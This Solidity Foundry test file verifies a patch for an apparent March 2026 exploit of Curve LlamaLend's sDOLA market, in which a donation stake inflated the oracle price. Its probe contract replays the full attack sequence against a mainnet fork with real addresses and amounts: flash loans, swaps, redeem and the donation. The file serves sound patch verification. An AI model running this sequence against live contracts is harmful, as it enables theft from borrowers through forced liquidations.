// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.23;

import "forge-std/Test.sol";
import {AttackContract, Position} from "./Curve_LlamaLend_exp.sol";

// Patch verification for the Curve LlamaLend sDOLA market exploit (March 2026).
//
// The market's oracle (CryptoFromPoolVaultWAgg) multiplies the pool price by
// sDOLA.convertToAssets(1e18), read live. sDOLA's totalAssets() is
// DolaSavings.balanceOf(sDOLA), and DolaSavings.stake(amount, recipient) let anyone credit
// that balance: staking on behalf of sDOLA raises the share price with no shares minted. After
// the 16M crvUSD swap had put every borrower into soft liquidation, the attacker redeemed most
// of the sDOLA supply and staked 190,777 DOLA for sDOLA, lifting convertToAssets(1e18) from
// 1.189 to 1.353, and 27 positions became hard-liquidatable.
//
// The fix (patch/fix.diff): stake() credits only the caller (`require(recipient == msg.sender)`),
// so the vault's backing can no longer be raised from outside. sDOLA's own deposit() and
// buyDBR() stake for themselves and keep working. patch/runtime/<DolaSavings>.hex is the
// patched source compiled with the on-chain contract's exact compiler settings, immutables
// carried over; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2026-03-Curve_LlamaLend_exp --match-path test/Curve_LlamaLend_patch.sol -vv

interface IDolaSavingsFull {
    function stake(uint256 amount, address recipient) external;
    function unstake(uint256 amount) external;
    function balanceOf(address user) external view returns (uint256);
    function totalSupply() external view returns (uint256);
}

interface ISDola {
    function deposit(uint256 assets, address receiver) external returns (uint256);
    function redeem(uint256 shares, address receiver, address owner) external returns (uint256);
    function convertToAssets(uint256 shares) external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function totalAssets() external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IToken {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IController {
    function n_loans() external view returns (uint256);
    function users_to_liquidate() external returns (Position[] memory);
}

interface IMorpho {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface IPool {
    function exchange(int128 i, int128 j, uint256 dx, uint256 min_dy) external;
    function exchange_underlying(int128 i, int128 j, uint256 dx, uint256 min_dy) external;
}

interface IScrvUSD {
    function deposit(uint256 assets, address receiver) external;
    function approve(address, uint256) external;
}

interface ILlamma {
    function exchange(uint256 i, uint256 j, uint256 in_amount, uint256 min_amount) external returns (uint256[2] memory);
}

interface IWethLoan {
    function create_loan(uint256 collateral, uint256 debt, uint256 nBands) external payable;
}

interface IWETH9 {
    function withdraw(uint256) external;
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

address constant DOLA_SAVINGS = 0xE5f24791E273Cb96A1f8E5B67Bc2397F0AD9B8B4;
address constant SDOLA = 0xb45ad160634c528Cc3D2926d9807104FA3157305;
address constant DOLA = 0x865377367054516e17014CcdED1e7d814EDC9ce4;
address constant SDOLA_CONTROLLER = 0xaD444663c6C92B497225c6cE65feE2E7F78BFb86;

/// Runs the PoC's attack (test/Curve_LlamaLend_exp.sol, AttackContract) up to the liquidation
/// sweep, optionally WITHOUT the stake-for-sDOLA donation, then reverts with how many positions
/// the sDOLA controller reports as liquidatable and the sDOLA share price at that point.
/// Used to show that the 16M crvUSD swap and the supply-shrinking redeem alone make no position
/// liquidatable: the donation the fix removes is the step that turns them into a liquidation sweep.
contract LiquidatableProbe {
    error Probe(uint256 liquidatable, uint256 sharePrice);

    IMorpho constant morpho = IMorpho(0xBBBBBbbBBb9cC5e90e3b3Af64bdAF62C37EEFFCb);
    IToken constant usdc = IToken(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
    IWETH9 constant weth = IWETH9(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
    IToken constant crvUSD = IToken(0xf939E0A03FB07F59A73314E73794Be0E57ac1b4E);
    IToken constant alUSD = IToken(0xBC6DA0FE9aD5f3b0d58160288917AA56653660E9);
    IScrvUSD constant scrvUSD = IScrvUSD(0x0655977FEb2f289A4aB78af67BAB0d17aAb84367);
    ILlamma constant amm = ILlamma(0x0079885E248B572CdC4559A8B156745e2d8EA1f7);
    IWethLoan constant wethController = IWethLoan(0xA920De414eA4Ab66b97dA1bFE9e6EcA7d4219635);
    IPool constant alUSD_sDOLA = IPool(0x460638e6F7605B866736e38045C0DE8294d7D87f);
    IPool constant SAVE_DOLA = IPool(0x76A962BA6770068bCF454D34dDE17175611e6637);
    IPool constant alUSD_FRAXB3CRV_F = IPool(0xB30dA2376F63De30b42dC055C93fa474F31330A5);

    bool internal flashloanUsed;
    bool internal donate;

    constructor() {
        usdc.approve(address(alUSD_FRAXB3CRV_F), type(uint256).max);
        weth.approve(address(wethController), type(uint256).max);
        crvUSD.approve(address(scrvUSD), type(uint256).max);
    }

    function run(bool _donate) external {
        donate = _donate;
        morpho.flashLoan(address(usdc), 10_000_000_000_000, "");
    }

    function onMorphoFlashLoan(uint256, bytes calldata) external {
        if (!flashloanUsed) {
            flashloanUsed = true;
            morpho.flashLoan(address(weth), weth.balanceOf(address(morpho)), "");
            return;
        }
        // Same calls and amounts as AttackContract.onMorphoFlashLoan, lines 84-111.
        crvUSD.approve(address(amm), type(uint256).max);
        ISDola(SDOLA).approve(address(amm), type(uint256).max);
        IToken(DOLA).approve(SDOLA, type(uint256).max);
        IToken(DOLA).approve(DOLA_SAVINGS, type(uint256).max);
        alUSD.approve(address(alUSD_sDOLA), type(uint256).max);
        scrvUSD.approve(address(SAVE_DOLA), type(uint256).max);
        ISDola(SDOLA).approve(address(alUSD_sDOLA), type(uint256).max);
        ISDola(SDOLA).approve(address(SAVE_DOLA), type(uint256).max);

        alUSD_FRAXB3CRV_F.exchange_underlying(2, 0, 7_000_000_000_000, 1);
        alUSD_sDOLA.exchange(1, 0, 650_000_000_000_000_000_000_000, 1);

        uint256 wethAmount = weth.balanceOf(address(this));
        weth.withdraw(wethAmount);
        wethController.create_loan{value: wethAmount}(wethAmount, 25_000_000_000_000_000_000_000_000, 4);

        scrvUSD.deposit(7_000_000_000_000_000_000_000_000, address(this));
        SAVE_DOLA.exchange(0, 1, 370_000_000_000_000_000_000_000, 1);
        amm.exchange(0, 1, 16_000_000_000_000_000_000_000_000, 1);

        ISDola(SDOLA).redeem(ISDola(SDOLA).balanceOf(address(this)), address(this), address(this));
        if (donate) IDolaSavingsFull(DOLA_SAVINGS).stake(190_777_474_808_103_397_780_234, SDOLA);

        amm.exchange(0, 1, 0, 1);
        uint256 n = IController(SDOLA_CONTROLLER).users_to_liquidate().length;
        revert Probe(n, ISDola(SDOLA).convertToAssets(1e18));
    }

    receive() external payable {}
}

contract Curve_LlamaLend_patch is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xe5f24791e273cb96a1f8e5b67bc2397f0ad9b8b4.hex";

    AttackContract internal attack;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 24566936); // same fork as the PoC (attack block - 1)
        // owner = this test contract, as in the PoC. CREATE2: anvil_state.json already has code at
        // this test contract's first CREATE address (the PoC's own setUp() hits CreateCollision).
        attack = new AttackContract{salt: bytes32(uint256(0x11a3a))}();
        vm.label(DOLA_SAVINGS, "DolaSavings");
        vm.label(SDOLA, "sDOLA");
        vm.label(DOLA, "DOLA");
        vm.label(SDOLA_CONTROLLER, "sDOLA Controller");
    }

    function _applyPatch() internal {
        vm.etch(DOLA_SAVINGS, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Runs the probe and decodes its Probe(liquidatable, sharePrice) revert.
    function _probe(bool donate) internal returns (uint256 n, uint256 pps) {
        LiquidatableProbe probe = new LiquidatableProbe{salt: bytes32(uint256(donate ? 2 : 1))}();
        try probe.run(donate) {
            revert("probe must revert");
        } catch (bytes memory err) {
            require(err.length == 68 && bytes4(err) == LiquidatableProbe.Probe.selector, "unexpected probe revert");
            assembly {
                n := mload(add(err, 36))
                pps := mload(add(err, 68))
            }
        }
    }

    /// Control: on the original DolaSavings the PoC liquidates 27 sDOLA borrowers and keeps
    /// ~227,325 DOLA + ~6.94 WETH.
    function test_vulnerable_massLiquidation() public {
        uint256 loansBefore = IController(SDOLA_CONTROLLER).n_loans();
        uint256 ppsBefore = ISDola(SDOLA).convertToAssets(1e18);

        attack.start();
        attack.end();

        uint256 profit = IToken(DOLA).balanceOf(address(this));
        uint256 loansAfter = IController(SDOLA_CONTROLLER).n_loans();
        emit log_named_decimal_uint("vulnerable: sDOLA share price before", ppsBefore, 18);
        emit log_named_uint("vulnerable: sDOLA-market loans before", loansBefore);
        emit log_named_uint("vulnerable: sDOLA-market loans after", loansAfter);
        emit log_named_decimal_uint("vulnerable: attacker DOLA", profit, 18);
        emit log_named_decimal_uint("vulnerable: attacker WETH", IWETH9(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2).balanceOf(address(this)), 18);
        assertGt(profit, 227_000e18, "attacker keeps ~227k DOLA");
        // 27 borrowers liquidated, 1 loan opened by the attacker itself (line 135 of the PoC).
        assertEq(loansAfter, loansBefore - 27 + 1, "27 positions liquidated");
    }

    /// Control, step by step (original code): the donation is what makes the positions liquidatable.
    function test_vulnerable_donationMakesPositionsLiquidatable() public {
        (uint256 nWith, uint256 ppsWith) = _probe(true);
        (uint256 nWithout, uint256 ppsWithout) = _probe(false);
        emit log_named_decimal_uint("vulnerable: share price after swap+redeem, no donation", ppsWithout, 18);
        emit log_named_uint("vulnerable: liquidatable positions, no donation", nWithout);
        emit log_named_decimal_uint("vulnerable: share price after swap+redeem+donation", ppsWith, 18);
        emit log_named_uint("vulnerable: liquidatable positions, with donation", nWith);
        assertEq(nWith, 27, "with the stake-for-sDOLA donation 27 positions are liquidatable");
        assertEq(nWithout, 0, "the swap and the redeem alone make no position liquidatable");
        assertGt(ppsWith, ppsWithout * 113 / 100, "the donation lifts the share price by more than 13%");
    }

    /// The same attack against the patched DolaSavings: the stake-for-sDOLA call reverts with
    /// "Only self", the whole transaction unwinds, no borrower is liquidated, nothing is gained.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 loansBefore = IController(SDOLA_CONTROLLER).n_loans();
        uint256 ppsBefore = ISDola(SDOLA).convertToAssets(1e18);
        uint256 sDolaStakeBefore = IDolaSavingsFull(DOLA_SAVINGS).balanceOf(SDOLA);

        vm.expectRevert(bytes("Only self"));
        attack.start();
        attack.end();

        emit log_named_uint("patched: sDOLA-market loans before", loansBefore);
        emit log_named_uint("patched: sDOLA-market loans after", IController(SDOLA_CONTROLLER).n_loans());
        emit log_named_decimal_uint("patched: sDOLA share price after", ISDola(SDOLA).convertToAssets(1e18), 18);
        emit log_named_decimal_uint("patched: attacker DOLA", IToken(DOLA).balanceOf(address(this)), 18);
        assertEq(IController(SDOLA_CONTROLLER).n_loans(), loansBefore, "no borrower liquidated");
        assertEq(ISDola(SDOLA).convertToAssets(1e18), ppsBefore, "sDOLA share price unchanged");
        assertEq(IDolaSavingsFull(DOLA_SAVINGS).balanceOf(SDOLA), sDolaStakeBefore, "sDOLA backing unchanged");
        assertEq(IToken(DOLA).balanceOf(address(this)), 0, "attacker gains no DOLA");
    }

    /// Without the donation (the only call the patch rejects), the rest of the attack makes no
    /// position liquidatable on the patched code either.
    function test_patched_swapAloneLiquidatesNobody() public {
        _applyPatch();
        (uint256 n, uint256 pps) = _probe(false);
        emit log_named_decimal_uint("patched: share price after swap+redeem", pps, 18);
        emit log_named_uint("patched: liquidatable positions", n);
        assertEq(n, 0, "no position liquidatable");
    }

    /// Honest flows still work on the patched DolaSavings: staking/unstaking for yourself, and
    /// sDOLA deposit/redeem (sDOLA stakes for itself). Staking for someone else now reverts.
    function test_patched_stakeAndSDolaStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        deal(DOLA, alice, 2_000e18);

        // DolaSavings: stake for yourself and unstake.
        vm.startPrank(alice);
        IToken(DOLA).approve(DOLA_SAVINGS, type(uint256).max);
        IDolaSavingsFull(DOLA_SAVINGS).stake(500e18, alice);
        assertEq(IDolaSavingsFull(DOLA_SAVINGS).balanceOf(alice), 500e18, "stake credited to alice");
        IDolaSavingsFull(DOLA_SAVINGS).unstake(500e18);
        assertEq(IDolaSavingsFull(DOLA_SAVINGS).balanceOf(alice), 0, "unstaked");

        // Crediting someone else (or the sDOLA vault) is rejected.
        vm.expectRevert(bytes("Only self"));
        IDolaSavingsFull(DOLA_SAVINGS).stake(100e18, bob);
        vm.expectRevert(bytes("Only self"));
        IDolaSavingsFull(DOLA_SAVINGS).stake(100e18, SDOLA);

        // sDOLA: deposit (sDOLA stakes the DOLA for itself) and redeem at an unchanged share price.
        uint256 pps = ISDola(SDOLA).convertToAssets(1e18);
        uint256 backingBefore = IDolaSavingsFull(DOLA_SAVINGS).balanceOf(SDOLA);
        IToken(DOLA).approve(SDOLA, type(uint256).max);
        uint256 shares = ISDola(SDOLA).deposit(1_000e18, alice);
        assertEq(IDolaSavingsFull(DOLA_SAVINGS).balanceOf(SDOLA), backingBefore + 1_000e18, "sDOLA staked the deposit");
        assertApproxEqAbs(ISDola(SDOLA).convertToAssets(1e18), pps, 1, "deposit leaves the share price unchanged");
        uint256 out = ISDola(SDOLA).redeem(shares, alice, alice);
        vm.stopPrank();
        assertApproxEqAbs(out, 1_000e18, 2, "redeem returns the deposit");
        assertEq(IToken(DOLA).balanceOf(alice), 2_000e18 - 1_000e18 + out, "alice's DOLA accounted");
        emit log_named_decimal_uint("patched: sDOLA deposit 1000 DOLA -> shares", shares, 18);
        emit log_named_decimal_uint("patched: redeem -> DOLA", out, 18);
    }
}
